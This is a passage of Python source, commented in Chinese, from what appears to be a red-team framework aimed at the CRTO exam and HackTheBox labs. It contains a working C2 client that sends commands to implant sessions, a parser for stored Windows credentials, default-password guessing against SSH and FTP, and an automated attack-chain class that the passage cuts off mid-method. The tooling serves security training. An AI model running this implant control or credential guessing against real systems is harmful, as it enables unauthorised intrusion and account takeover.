    def parse_dir_output(self, output: str) -> List[Dict[str, str]]:
        """
        解析 `dir` 命令的輸出。
        """
        files_and_dirs = []
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                continue
            
            # 過濾掉開頭和結尾的摘要信息
            if line.startswith("Volume in drive") or \
               line.startswith("Volume Serial Number") or \
               line.startswith("Directory of") or \
               line.endswith("File(s)") or \
               line.endswith("Dir(s)"):
                continue

            match = re.match(r'(\d{2}/\d{2}/\d{4})\s+(\d{2}:\d{2}\s+[AP]M)\s+(<DIR>|\d+)\s+(.*)', line)
            if match:
                date, time_str, type_or_size, name = match.groups()
                files_and_dirs.append({
                    "name": name.strip(),
                    "type": "directory" if type_or_size == "<DIR>" else "file",
                    "date": date,
                    "time": time_str,
                    "size": int(type_or_size) if type_or_size != "<DIR>" else None
                })
        return files_and_dirs

    def parse_cmdkey_list_output(self, output: str) -> List[Dict[str, str]]:
        """
        解析 `cmdkey /list` 命令的輸出。
        """
        credentials = []
        current_cred = {}
        lines = output.strip().split('\n')

        for line in lines:
            line = line.strip()
            if not line:
                if current_cred: # 新的憑證開始，保存上一個
                    credentials.append(current_cred)
                    current_cred = {}
                continue

            if "Target:" in line:
                if current_cred: # 確保前一個憑證被保存
                    credentials.append(current_cred)
                current_cred = {"Target": line.split(":", 1)[1].strip()}
            elif "Type:" in line and current_cred:
                current_cred["Type"] = line.split(":", 1)[1].strip()
            elif "User:" in line and current_cred:
                current_cred["User"] = line.split(":", 1)[1].strip()
            elif "LocalName:" in line and current_cred:
                current_cred["LocalName"] = line.split(":", 1)[1].strip()
            elif "Comment:" in line and current_cred:
                current_cred["Comment"] = line.split(":", 1)[1].strip()
        
        if current_cred: # 添加最後一個憑證
            credentials.append(current_cred)
        
        return credentials

class C2Client:
    """
    v1.0: 負責處理與 C2 監聽器的 HTTP/S 通信，包括發送命令和接收輸出。
    """
    def __init__(self, c2_url: str, session_timeout: int = 30):
        """
        初始化 C2 客戶端。

        Args:
            c2_url: C2 監聽器的基本 URL (例如 https://127.0.0.1:8443)。
            session_timeout: 從 C2 獲取結果的超時時間 (秒)。
        """
        self.c2_url = c2_url.rstrip('/')
        self.session_timeout = session_timeout
        self.console = Console()
        self.session_id = None # 當前會話ID
        self.task_id_counter = 0 # 任務ID計數器

        # 由於是 HTTPS，需要處理證書問題。在實驗環境中，通常會禁用驗證。
        self.verify_ssl = False # 在生產環境中應為 True，並配置正確證書

    def get_sessions(self) -> List[Dict[str, Any]]:
        """
        從 C2 監聽器獲取所有活躍的植入物會話。
        """
        try:
            response = requests.get(f"{self.c2_url}/api/v1/sessions", verify=self.verify_ssl, timeout=5)
            response.raise_for_status() # 對於 4xx/5xx 錯誤拋出異常
            sessions = response.json().get('sessions', [])
            self.console.print(f"[green]✅ 成功獲取 {len(sessions)} 個 C2 會話。[/green]")
            return sessions
        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 C2 監聽器 ({self.c2_url}): {e}[/bold red]")
            return []
        except requests.exceptions.RequestException as e:
            self.console.print(f"[bold red]❌ 獲取 C2 會話時發生錯誤: {e}[/bold red]")
            return []

    def set_active_session(self, session_id: str) -> bool:
        """
        設置當前活躍的會話 ID。
        """
        sessions = self.get_sessions()
        if any(s['id'] == session_id for s in sessions):
            self.session_id = session_id
            self.console.print(f"[green]✅ 已設定活躍會話 ID: {session_id}.[/green]")
            return True
        self.console.print(f"[bold red]❌ 無效的會話 ID: {session_id}.[/bold red]")
        return False

    def send_command(self, command: str, session_id: Optional[str] = None) -> Optional[str]:
        """
        向指定的植入物會話發送命令並獲取輸出。
        """
        target_session_id = session_id if session_id else self.session_id
        if not target_session_id:
            self.console.print("[bold red]❌ 錯誤: 未指定會話 ID 且沒有活躍會話。[/bold red]")
            return None

        self.task_id_counter += 1
        task_id = f"task_{self.task_id_counter}"

        try:
            # 1. 將命令提交為任務
            task_data = {"session_id": target_session_id, "task_id": task_id, "command": base64.b64encode(command.encode()).decode()}
            response = requests.post(f"{self.c2_url}/api/v1/tasks/submit", json=task_data, verify=self.verify_ssl, timeout=10)
            response.raise_for_status()
            self.console.print(f"[green]✅ 命令 '{command}' 已提交給會話 {target_session_id} (任務ID: {task_id})。[/green]")

            # 2. 輪詢結果
            start_time = time.time()
            while time.time() - start_time < self.session_timeout:
                result_data = {"session_id": target_session_id, "task_id": task_id}
                response = requests.post(f"{self.c2_url}/api/v1/results/get", json=result_data, verify=self.verify_ssl, timeout=10)
                response.raise_for_status()
                
                result_json = response.json()
                if result_json.get('status') == 'completed' and result_json.get('output') is not None:
                    output = base64.b64decode(result_json['output']).decode(errors='ignore')
                    self.console.print(f"[green]✅ 從會話 {target_session_id} 收到命令輸出 (任務ID: {task_id}).[/green]")
                    self.console.print("[dim]---- 命令輸出 ----[/dim]")
                    self.console.print(output)
                    self.console.print("[dim]----------------[/dim]")
                    return output
                elif result_json.get('status') == 'pending':
                    self.console.print("[dim]⏳ 等待命令結果...[/dim]")
                    time.sleep(2) # 等待2秒後再次輪詢
                else:
                    self.console.print(f"[yellow]⚠️ C2 返回未知狀態或錯誤: {result_json}[/yellow]")
                    return None
            
            self.console.print(f"[bold red]❌ 從會話 {target_session_id} 獲取命令結果超時 (任務ID: {task_id}).[/bold red]")
            return None

        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 C2 監聽器 ({self.c2_url}): {e}[/bold red]")
            return None
        except requests.exceptions.RequestException as e:
            self.console.print(f"[bold red]❌ 向 C2 發送命令或獲取結果時發生錯誤: {e}[/bold red]")
            return None
        except Exception as e:
            self.console.print(f"[bold red]❌ 處理 C2 通信時發生未知錯誤: {e}[/bold red]")
            return None

class CRTORedTeamAssistant:
    """CRTO紅隊助手框架 - 專業版"""
    
    def __init__(self):
        """初始化框架"""
        self.version = "2.0"
        self.name = "CRTO紅隊助手框架"
        self.start_time = datetime.now()
        
        # 合規性檢查
        self.compliance_mode = "training"  # training, exam, lab
        self.max_threads = 10
        self.request_delay = 0.1
        
        # 核心模組
        try:
            self.network_scanner = NetworkScanner()
        except EnvironmentError as e:
            console.print(f"[bold red]❌ 核心模組初始化失敗: {e}[/bold red]")
            sys.exit(1)
            
        self.web_analyzer = WebAnalyzer()
        self.credential_manager = CredentialManager()
        self.evidence_collector = EvidenceCollector()
        self.report_generator = ReportGenerator()
        self.internal_recon = InternalRecon()
        self.privilege_escalation_checker = PrivilegeEscalationChecker()
        self.credential_dumper = CredentialDumper()
        self.lateral_movement = LateralMovement()
        self.kerberos_attacker = KerberosAttacker()
        self.evasion = Evasion()
        self.loot_manager = LootManager() # 新增: LootManager 初始化
        self.ai_suggestion_engine = AISuggestionEngine() # 初始化AI建議引擎
        self.output_analyzer = OutputAnalyzer() # 初始化輸出分析器
        self.c2_client = None # 稍後在 scan 方法中初始化 C2 客戶端
        
        # 狀態追蹤
        self.findings = []
        self.targets = []
        self.credentials = {}
        self.session_log = []
        
        # 設置日誌
        self.setup_logging()
        
        console.print(f"[green]✅ {self.name} v{self.version} 初始化完成[/green]")
        console.print(f"[yellow]⚠️  合規模式: {self.compliance_mode}[/yellow]")
    
    def setup_logging(self):
        """設置日誌系統"""
        log_dir = "logs"
        if not os.path.exists(log_dir):
            os.makedirs(log_dir)
        
        log_file = os.path.join(log_dir, f"crto_session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
        
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file, encoding='utf-8'),
                logging.StreamHandler()
            ]
        )
        
        self.logger = logging.getLogger(__name__)
        self.logger.info(f"CRTO框架啟動 - 版本 {self.version}")
    
    def display_banner(self):
        """顯示橫幅"""
        banner = f"""
╔══════════════════════════════════════════════════════════════╗
║                   🎯 CRTO紅隊助手框架 v{self.version}                   ║
║                                                              ║
║  專為CRTO認證考試和合法紅隊演練設計的專業工具                      ║
║                                                              ║
║  核心功能:                                                    ║
║  • 網路偵察與掃描                                              ║
║  • Web應用程式安全測試                                          ║
║  • 憑證管理與分析                                              ║
║  • 證據收集與報告生成                                          ║
║  • MITRE ATT&CK技術對應                                      ║
║                                                              ║
║  ⚠️  僅用於合法授權的安全測試                                   ║
╚══════════════════════════════════════════════════════════════╝
        """
        console.print(banner, style="cyan")
    
    def display_main_menu(self):
        """顯示主菜單"""
        table = Table(title="🎯 CRTO紅隊助手框架 - 主功能選單")
        table.add_column("編號", justify="center", style="cyan")
        table.add_column("功能", style="magenta")
        table.add_column("描述", style="green")
        table.add_column("MITRE ATT&CK", style="yellow")
        
        # 偵察功能
        table.add_row("1", "🔍 網路偵察", "端口掃描、服務枚舉", "T1046")
        table.add_row("2", "🌐 Web應用掃描", "Web漏洞檢測", "T1190")
        table.add_row("3", "📋 域枚舉", "AD環境信息收集", "T1087")
        
        # 初始訪問
        table.add_row("4", "🎯 漏洞利用", "已知漏洞利用", "T1190")
        table.add_row("5", "🔑 憑證測試", "弱憑證檢測", "T1110")
        table.add_row("6", "📧 釣魚模擬", "社交工程測試", "T1566")
        
        # 後利用
        table.add_row("7", "🏃 橫向移動", "內網滲透", "T1021")
        table.add_row("8", "⬆️ 權限提升", "提權技術", "T1548")
        table.add_row("9", "💾 持久化", "持久化技術", "T1053")
        table.add_row("10", "🤖 AI輔助掃描", "自動化攻擊鏈", "N/A")
        
        # HTB 攻擊
        table.add_row("14", "🎯 HTB自動攻擊", "HackTheBox完整攻擊鏈", "全鏈攻擊")
        table.add_row("15", "🏠 本地測試", "快速測試本地環境", "本地掃描")
        
        # 工具與報告
        table.add_row("11", "📊 生成報告", "專業測試報告", "N/A")
        table.add_row("12", "🔧 工具管理", "外部工具整合", "N/A")
        table.add_row("13", "⚙️ 設置選項", "框架配置", "N/A")
        
        table.add_row("0", "❌ 退出", "結束程式", "N/A")
        
        console.print(table)
    
    def network_reconnaissance(self):
        """網路偵察功能"""
        console.print("\n[bold cyan]🔍 網路偵察模組[/bold cyan]")
        
        target = console.input("[yellow]請輸入目標IP或域名: [/yellow]")
        if not target:
            console.print("[red]❌ 目標不能為空[/red]")
            return
        
        profile = console.input("[yellow]請選擇掃描策略 (quick, default, full) [default]: [/yellow]").strip() or "default"
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'network_reconnaissance',
            'target': target,
            'technique': 'T1046'
        })
        
        # 執行掃描
        results = self.network_scanner.run_scan(target, profile=profile)
        
        if results and results.get('hosts'):
            host_results = results['hosts'][0] # 假設只掃描一個目標
            self.findings.extend(host_results.get('ports', []))
            console.print(f"[green]✅ 發現 {len(host_results.get('ports', []))} 個開放端口[/green]")
            
            # 顯示結果
            table = Table(title=f"掃描結果 - {host_results.get('address', target)}")
            table.add_column("端口", justify="center", style="cyan")
            table.add_column("狀態", justify="center", style="green")
            table.add_column("服務", style="magenta")
            table.add_column("版本", style="yellow")
            
            for port_info in host_results.get('ports', []):
                table.add_row(
                    str(port_info.get('port_id')),
                    port_info.get('state'),
                    port_info.get('service'),
                    port_info.get('version', 'N/A')
                )
            
            console.print(table)
        else:
            console.print("[yellow]⚠️ 未發現開放端口或掃描失敗[/yellow]")
    
    def web_application_scan(self):
        """Web應用程式掃描"""
        console.print("\n[bold cyan]🌐 Web應用程式掃描模組[/bold cyan]")
        
        target_url = console.input("[yellow]請輸入目標URL: [/yellow]")
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'http://' + target_url
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'web_application_scan',
            'target': target_url,
            'technique': 'T1190'
        })
        
        # 執行Web掃描
        results = self.web_analyzer.analyze_target(target_url)
        
        if results:
            self.findings.extend(results)
            console.print(f"[green]✅ 完成Web應用掃描[/green]")
            
            # 顯示結果
            for result in results:
                if result['risk_level'] == 'High':
                    console.print(f"[red]🚨 高風險: {result['finding']}[/red]")
                elif result['risk_level'] == 'Medium':
                    console.print(f"[yellow]⚠️ 中風險: {result['finding']}[/yellow]")
                else:
                    console.print(f"[blue]ℹ️ 低風險: {result['finding']}[/blue]")
    
    def domain_enumeration(self):
        """域枚舉功能"""
        console.print("\n[bold cyan]📋 域枚舉模組[/bold cyan]")
        
        domain = console.input("[yellow]請輸入域名: [/yellow]")
        if not domain:
            console.print("[red]❌ 域名不能為空[/red]")
            return
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'domain_enumeration',
            'target': domain,
            'technique': 'T1087'
        })
        
        console.print(f"[blue]🔍 正在枚舉域: {domain}[/blue]")
        
        # DNS枚舉
        dns_results = self._dns_enumeration(domain)
        
        # 子域枚舉
        subdomain_results = self._subdomain_enumeration(domain)
        
        # 顯示結果
        if dns_results or subdomain_results:
            table = Table(title=f"域枚舉結果 - {domain}")
            table.add_column("類型")
            table.add_column("記錄")
            table.add_column("值")
            
            for result in dns_results:
                table.add_row("DNS", result['type'], result['value'])
            
            for subdomain in subdomain_results:
                table.add_row("子域", subdomain, "發現")
            
            console.print(table)
    
    def _dns_enumeration(self, domain):
        """DNS枚舉"""
        results = []
        try:
            import dns.resolver
            
            record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME']
            
            for record_type in record_types:
                try:
                    answers = dns.resolver.resolve(domain, record_type)
                    for rdata in answers:
                        results.append({
                            'type': record_type,
                            'value': str(rdata)
                        })
                except:
                    continue
                    
        except ImportError:
            console.print("[yellow]⚠️ 需要安裝dnspython: pip install dnspython[/yellow]")
        
        return results
    
    def _subdomain_enumeration(self, domain):
        """子域枚舉"""
        subdomains = []
        common_subdomains = [
            'www', 'mail', 'ftp', 'admin', 'test', 'dev', 'api', 
            'staging', 'beta', 'demo', 'secure', 'vpn', 'portal'
        ]
        
        for subdomain in common_subdomains:
            full_domain = f"{subdomain}.{domain}"
            try:
                socket.gethostbyname(full_domain)
                subdomains.append(full_domain)
            except socket.gaierror:
                continue
        
        return subdomains
    
    def credential_testing(self):
        """憑證測試功能"""
        console.print("\n[bold cyan]🔑 憑證測試模組[/bold cyan]")
        
        target = console.input("[yellow]請輸入目標服務 (IP:PORT): [/yellow]")
        service = console.input("[yellow]請輸入服務類型 (ssh/rdp/smb/ftp): [/yellow]")
        
        if not target or not service:
            console.print("[red]❌ 目標和服務類型不能為空[/red]")
            return
        
        # 記錄到session
        self.session_log.append({
            'timestamp': datetime.now().isoformat(),
            'action': 'credential_testing',
            'target': target,
            'service': service,
            'technique': 'T1110'
        })
        
        # 使用常見憑證列表
        common_creds = [
            ('admin', 'admin'),
            ('administrator', 'administrator'),
            ('root', 'root'),
            ('admin', 'password'),
            ('admin', '123456'),
            ('guest', 'guest'),
            ('test', 'test')
        ]
        
        console.print(f"[blue]🔍 測試 {len(common_creds)} 組常見憑證...[/blue]")
        
        successful_creds = []
        for username, password in track(common_creds, description="測試憑證..."):
            if self._test_credential(target, service, username, password):
                successful_creds.append((username, password))
                console.print(f"[green]✅ 成功: {username}:{password}[/green]")
            
            time.sleep(self.request_delay)  # 避免被封鎖
        
        if successful_creds:
            self.credentials[target] = successful_creds
            console.print(f"[green]🎉 發現 {len(successful_creds)} 組有效憑證[/green]")
        else:
            console.print("[yellow]⚠️ 未發現有效憑證[/yellow]")
    
    def _test_credential(self, target, service, username, password):
        """測試單組憑證"""
        try:
            if service.lower() == 'ssh':
                return self._test_ssh_credential(target, username, password)
            elif service.lower() == 'ftp':
                return self._test_ftp_credential(target, username, password)
            else:
                return False
        except:
            return False
    
    def _test_ssh_credential(self, target, username, password):
        """測試SSH憑證"""
        try:
            import paramiko
            
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            host, port = target.split(':') if ':' in target else (target, 22)
            port = int(port)
            
            ssh.connect(host, port=port, username=username, password=password, timeout=5)
            ssh.close()
            return True
        except:
            return False
    
    def _test_ftp_credential(self, target, username, password):
        """測試FTP憑證"""
        try:
            import ftplib

            if ':' in target:
                host, port = target.split(':')
                port = int(port)
            else:
                host = target
                port = 21

            ftp = ftplib.FTP()
            ftp.connect(host, port, timeout=5)
            ftp.login(user=username, passwd=password)
            ftp.quit()
            return True
        except:
            return False
    
    def local_test_menu(self):
        """本地測試菜單"""
        console.print(Panel.fit(
            "[bold green]🏠 本地測試環境[/bold green]\n"
            "[cyan]快速測試本地服務和環境[/cyan]",
            border_style="green"
        ))
        
        # 檢測本地環境
        console.print("\n[yellow]🔍 正在檢測本地環境...[/yellow]\n")
        
        local_targets = self._detect_local_targets()
        
        if not local_targets:
            console.print("[yellow]⚠️ 未檢測到本地測試環境[/yellow]")
            console.print("\n[cyan]您可以：[/cyan]")
            console.print("1. 啟動 Docker 容器 (DVWA, WebGoat, Juice Shop)")
            console.print("2. 手動輸入目標")
            console.print("3. 查看測試環境管理器\n")
            
            choice = console.input("[yellow]是否手動輸入目標? (y/n): [/yellow]").lower()
            if choice == 'y':
                custom_target = console.input("[yellow]請輸入目標 (IP:PORT): [/yellow]").strip()
                if custom_target:
                    self._run_local_attack(custom_target, "自定義目標")
            return
        
        # 顯示可用目標
        table = Table(title="🎯 檢測到的本地測試環境")
        table.add_column("編號", justify="center", style="cyan", width=6)
        table.add_column("目標", style="yellow", width=20)
        table.add_column("服務", style="green", width=15)
        table.add_column("狀態", justify="center", style="magenta", width=10)
        
        for i, target in enumerate(local_targets, 1):
            table.add_row(
                str(i),
                f"{target['host']}:{target['port']}",
                target['service'],
                "✅ 在線"
            )
        
        console.print(table)
        
        # 快速測試選項
        console.print("\n[cyan]快速測試選項：[/cyan]")
        console.print("[yellow]1-{}.[/yellow] 測試指定目標".format(len(local_targets)))
        console.print("[yellow]A.[/yellow] 測試所有目標 (批量測試)")
        console.print("[yellow]C.[/yellow] 自定義目標")
        console.print("[yellow]0.[/yellow] 返回主菜單")
        
        choice = console.input("\n[yellow]請選擇: [/yellow]").strip().upper()
        
        if choice == '0':
            return
        elif choice == 'A':
            # 批量測試
            console.print("\n[bold cyan]🚀 開始批量測試所有目標...[/bold cyan]\n")
            for target in local_targets:
                self._run_local_attack(f"{target['host']}:{target['port']}", target['service'])
                console.print("\n" + "="*60 + "\n")
        elif choice == 'C':
            custom_target = console.input("[yellow]請輸入目標 (IP:PORT): [/yellow]").strip()
            if custom_target:
                self._run_local_attack(custom_target, "自定義目標")
        elif choice.isdigit():
            idx = int(choice) - 1
            if 0 <= idx < len(local_targets):
                target = local_targets[idx]
                self._run_local_attack(f"{target['host']}:{target['port']}", target['service'])
            else:
                console.print("[red]❌ 無效的選擇[/red]")
        else:
            console.print("[red]❌ 無效的選擇[/red]")
    
    def _detect_local_targets(self):
        """檢測本地測試目標"""
        import socket
        
        targets = []
        
        # 常見的本地測試端口
        test_ports = [
            (80, "HTTP/DVWA"),
            (443, "HTTPS"),
            (8080, "HTTP-Alt/WebGoat"),
            (8443, "HTTPS-Alt"),
            (3000, "Juice Shop"),
            (3306, "MySQL"),
            (5432, "PostgreSQL"),
            (6379, "Redis"),
            (27017, "MongoDB"),
            (9200, "Elasticsearch"),
        ]
        
        console.print("[dim]掃描常見端口...[/dim]")
        
        for port, service in test_ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                result = sock.connect_ex(('127.0.0.1', port))
                sock.close()
                
                if result == 0:
                    targets.append({
                        'host': 'localhost',
                        'port': port,
                        'service': service
                    })
                    console.print(f"[green]✅ 發現: {service} (端口 {port})[/green]")
            except:
                pass
        
        return targets
    
    def _run_local_attack(self, target, service_name):
        """運行本地攻擊"""
        console.print(f"\n[bold cyan]🎯 開始測試: {service_name}[/bold cyan]")
        console.print(f"[yellow]目標: {target}[/yellow]\n")
        
        # 解析目標
        if ':' in target:
            host = target.split(':')[0]
        else:
            host = target
        
        console.print("[cyan]選擇測試模式：[/cyan]")
        console.print("[yellow]1.[/yellow] 快速掃描 (端口+服務識別)")
        console.print("[yellow]2.[/yellow] 完整攻擊 (HTB工具完整鏈)")
        console.print("[yellow]3.[/yellow] Web漏洞掃描 (僅Web)")
        
        mode = console.input("\n[yellow]請選擇模式 [1-3]: [/yellow]").strip() or "1"
        
        if mode == '1':
            # 快速掃描
            self._quick_local_scan(host)
        elif mode == '2':
            # 完整攻擊
            console.print("\n[yellow]啟動 HTB 完整攻擊鏈...[/yellow]\n")
            attacker = HTBAutoAttacker(host, "1")
            attacker.execute_full_attack_chain()
        elif mode == '3':
            # Web掃描
            self._web_vulnerability_scan(target)
    
    def _quick_local_scan(self, target):
        """快速本地掃描"""
        console.print(f"\n[bold cyan]🔍 快速掃描: {target}[/bold cyan]\n")
        
        # 端口掃描
        console.print("[yellow]📡 端口掃描...[/yellow]")
        results = self.network_scanner.run_scan(target, profile='quick')
        
        if results and results.get('hosts'):
            host_results = results['hosts'][0]
            
            # 顯示結果
            table = Table(title=f"掃描結果 - {target}")
            table.add_column("端口", justify="center", style="cyan")
            table.add_column("狀態", justify="center", style="green")
            table.add_column("服務", style="magenta")
            table.add_column("版本", style="yellow")
            
            for port_info in host_results.get('ports', []):
                table.add_row(
                    str(port_info.get('port_id')),
                    port_info.get('state'),
                    port_info.get('service'),
                    port_info.get('version', 'N/A')
                )
            
            console.print(table)
            console.print(f"\n[green]✅ 發現 {len(host_results.get('ports', []))} 個開放端口[/green]")
        else:
            console.print("[yellow]⚠️ 未發現開放端口或掃描失敗[/yellow]")
    
    def _web_vulnerability_scan(self, target):
        """Web漏洞掃描"""
        console.print(f"\n[bold cyan]🌐 Web漏洞掃描: {target}[/bold cyan]\n")
        
        # 構建URL
        if not target.startswith('http'):
            if ':443' in target or ':8443' in target:
                url = f"https://{target}"
            else:
                url = f"http://{target}"
        else:
            url = target
        
        console.print(f"[yellow]目標URL: {url}[/yellow]\n")
        
        # Web掃描
        console.print("[yellow]🔍 執行Web應用掃描...[/yellow]")
        results = self.web_analyzer.scan_target(url)
        
        if results:
            # 顯示漏洞
            table = Table(title="發現的Web漏洞")
            table.add_column("漏洞類型", style="red")
            table.add_column("嚴重程度", justify="center", style="yellow")
            table.add_column("位置", style="cyan")
            
            for finding in results:
                table.add_row(
                    finding.get('type', 'Unknown'),
                    finding.get('severity', 'Unknown'),
                    finding.get('location', 'N/A')
                )
            
            console.print(table)
            console.print(f"\n[red]🚨 共發現 {len(results)} 個漏洞[/red]")
        else:
            console.print("[green]✅ 未發現明顯漏洞[/green]")
    
    def htb_auto_attack(self):
        """HTB自動攻擊主功能"""
        console.print(Panel.fit(
            "[bold red]🎯 HTB 自動攻擊系統[/bold red]\n"
            "[bold cyan]HackTheBox 完整攻擊鏈自動化[/bold cyan]\n"
            "[yellow]提供從掃描到提權的完整自動化攻擊[/yellow]",
            border_style="red"
        ))
        
        target = console.input("\n[yellow]請輸入 HTB 目標 IP: [/yellow]").strip()
        if not target:
            console.print("[red]❌ 目標 IP 不能為空[/red]")
            return
        
        # 攻擊模式選擇
        console.print("\n[cyan]選擇攻擊模式：[/cyan]")
        console.print("[yellow]1.[/yellow] 快速攻擊 (常見漏洞)")
        console.print("[yellow]2.[/yellow] 完整攻擊 (深度掃描+所有漏洞)")
        console.print("[yellow]3.[/yellow] 自定義攻擊 (選擇攻擊模組)")
        
        mode = console.input("\n[yellow]請選擇模式 [1-3]: [/yellow]").strip() or "1"
        
        # 創建HTB攻擊器
        attacker = HTBAutoAttacker(target, mode)
        attacker.execute_full_attack_chain()
    
    def run(self):
        """運行主程式"""
        self.logger.info("CRTO紅隊助手框架啟動")
        self.display_banner()
        try:
            while True:
                self.display_main_menu()
                choice = console.input("\n[yellow]請選擇功能 (0-15): [/yellow]")
                
                if choice == '0':
                    console.print("[green]👋 感謝使用CRTO紅隊助手框架![/green]")
                    break
                elif choice == '1':
                    self.network_reconnaissance()
                elif choice == '2':
                    self.web_application_scan()
                elif choice == '3':
                    self.domain_enumeration()
                elif choice == '5':
                    self.credential_testing()
                elif choice == '10':
                    target_ip = console.input("[yellow]請輸入目標IP進行AI輔助掃描: [/yellow]")
                    if target_ip:
                        mode_choice = console.input("[yellow]選擇模式 (1.互動式 2.全自動) [1]: [/yellow]").strip() or "1"
                        if mode_choice == '1':
                            self.scan(target_ip, interactive=True)
                        elif mode_choice == '2':
                            self.scan(target_ip, auto_mode=True)
                        else:
                            console.print("[red]❌ 無效的模式選擇。[/red]")
                    else:
                        console.print("[red]❌ 目標IP不能為空。[/red]")
                elif choice == '11':
                    self.generate_report()
                elif choice == '13':
                    self.settings_menu()
                elif choice == '4':
                    self.privilege_escalation_menu()
                elif choice == '6':
                    self.credential_access_menu()
                elif choice == '7':
                    self.lateral_movement_menu()
                elif choice == '8':
                    self.persistence_menu()
                elif choice == '9':
                    self.defense_evasion_menu()
                elif choice == '12':
                    self.loot_manager.display_loot_summary()
                elif choice == '14':
                    self.htb_auto_attack()
                elif choice == '15':
                    self.local_test_menu()
                else:
                    console.print("[yellow]⚠️ 功能開發中或無效選擇[/yellow]")
                
                console.input("\n[dim]按Enter繼續...[/dim]")
                
        except KeyboardInterrupt:
            console.print("\n[yellow]⚠️ 程式被用戶中斷[/yellow]")
        except Exception as e:
            console.print(f"[red]❌ 程式錯誤: {str(e)}[/red]")
            self.logger.error(f"程式錯誤: {str(e)}")


class HTBAutoAttacker:
    """HTB自動攻擊器 - 完整攻擊鏈實現"""
    
    def __init__(self, target: str, mode: str = "1"):
        self.target = target
        self.mode = mode
        self.console = Console()
        self.scan_results = {}
        self.vulnerabilities = []
        self.credentials = []
        self.shells = []
        self.flags = []
        self.attack_log = []
        
        # 初始化攻擊模組
        try:
            self.network_scanner = NetworkScanner()
        except:
            self.console.print("[yellow]⚠️ NetworkScanner 初始化失敗，使用簡化掃描[/yellow]")
            self.network_scanner = None
        
        self.session_id = f"HTB_{int(time.time())}"
        self.start_time = datetime.now()
        
    def execute_full_attack_chain(self):
        """執行完整攻擊鏈"""
        try:
            self.console.print(f"\n[bold green]🚀 開始攻擊 HTB 目標: {self.target}[/bold green]")
            self.console.print(f"[yellow]會話ID: {self.session_id}[/yellow]")
            self.console.print(f"[yellow]攻擊模式: {self._get_mode_name()}[/yellow]\n")
            
            # 階段1: 偵察與掃描
            self.phase_reconnaissance()
            
            # 階段2: 漏洞掃描與識別
            self.phase_vulnerability_scan()
            
            # 階段3: 漏洞利用
            self.phase_exploitation()
            
            # 階段4: 後滲透
            self.phase_post_exploitation()
            
            # 階段5: 提權
            self.phase_privilege_escalation()
            
            # 階段6: 旗標收集
            self.phase_flag_collection()
            
            # 生成報告
            self.generate_attack_report()
            
        except KeyboardInterrupt:
            self.console.print("\n[yellow]⚠️ 攻擊被用戶中斷[/yellow]")
            self.generate_attack_report()
        except Exception as e:
            self.console.print(f"\n[red]❌ 攻擊過程發生錯誤: {e}[/red]")
            import traceback
            traceback.print_exc()
    
    def _get_mode_name(self):
        """獲取模式名稱"""
        modes = {
            "1": "快速攻擊",
            "2": "完整攻擊",
            "3": "自定義攻擊"
        }
        return modes.get(self.mode, "快速攻擊")
    
    def phase_reconnaissance(self):
        """階段1: 偵察與掃描"""
        self.console.print(Panel(
            "[bold cyan]🔍 階段 1/6: 偵察與掃描[/bold cyan]",
            border_style="cyan"
        ))
        
        # 1. Ping 掃描
        self.console.print("[yellow]📡 執行主機存活檢測...[/yellow]")
        if self._ping_target():
            self.console.print(f"[green]✅ 目標 {self.target} 在線[/green]")
        else:
            self.console.print(f"[yellow]⚠️ 目標可能離線或阻止 ICMP[/yellow]")
        
        # 2. 端口掃描
        self.console.print("\n[yellow]🔍 執行端口掃描...[/yellow]")
        self.scan_results = self._port_scan()
        
        if self.scan_results:
            self._display_scan_results()
        
        # 3. 服務識別
        self.console.print("\n[yellow]🔎 執行服務識別...[/yellow]")
        self._service_detection()
        
        # 4. OS 指紋識別
        self.console.print("\n[yellow]💻 執行 OS 指紋識別...[/yellow]")
        self._os_detection()
        
        time.sleep(1)
    
    def phase_vulnerability_scan(self):
        """階段2: 漏洞掃描"""
        self.console.print(Panel(
            "[bold cyan]🎯 階段 2/6: 漏洞掃描與識別[/bold cyan]",
            border_style="cyan"
        ))
        
        # 檢查常見服務的漏洞
        open_ports = self.scan_results.get('open_ports', [])
        
        for port_info in open_ports:
            port = port_info.get('port')
            service = port_info.get('service', 'unknown')
            
            self.console.print(f"\n[yellow]🔍 檢查 {service} ({port}) 的漏洞...[/yellow]")
            
            # HTTP/HTTPS 漏洞
            if port in [80, 443, 8080, 8443]:
                self._scan_web_vulnerabilities(port)
            
            # SSH 漏洞
            elif port == 22:
                self._scan_ssh_vulnerabilities(port)
            
            # SMB 漏洞
            elif port in [139, 445]:
                self._scan_smb_vulnerabilities(port)
            
            # FTP 漏洞
            elif port == 21:
                self._scan_ftp_vulnerabilities(port)
            
            # MySQL 漏洞
            elif port == 3306:
                self._scan_mysql_vulnerabilities(port)
            
            # RDP 漏洞
            elif port == 3389:
                self._scan_rdp_vulnerabilities(port)
        
        # 顯示發現的漏洞
        self._display_vulnerabilities()
        time.sleep(1)
    
    def phase_exploitation(self):
        """階段3: 漏洞利用"""
        self.console.print(Panel(
            "[bold cyan]💥 階段 3/6: 漏洞利用[/bold cyan]",
            border_style="cyan"
        ))
        
        if not self.vulnerabilities:
            self.console.print("[yellow]⚠️ 未發現可利用的漏洞[/yellow]")
            return
        
        # 按優先級排序漏洞
        sorted_vulns = sorted(self.vulnerabilities, key=lambda x: x.get('severity', 0), reverse=True)
        
        for vuln in sorted_vulns:
            vuln_type = vuln.get('type')
            port = vuln.get('port')
            
            self.console.print(f"\n[yellow]💥 嘗試利用: {vuln_type} (端口 {port})[/yellow]")
            
            # 根據漏洞類型執行利用
            if 'SQL注入' in vuln_type:
                result = self._exploit_sql_injection(vuln)
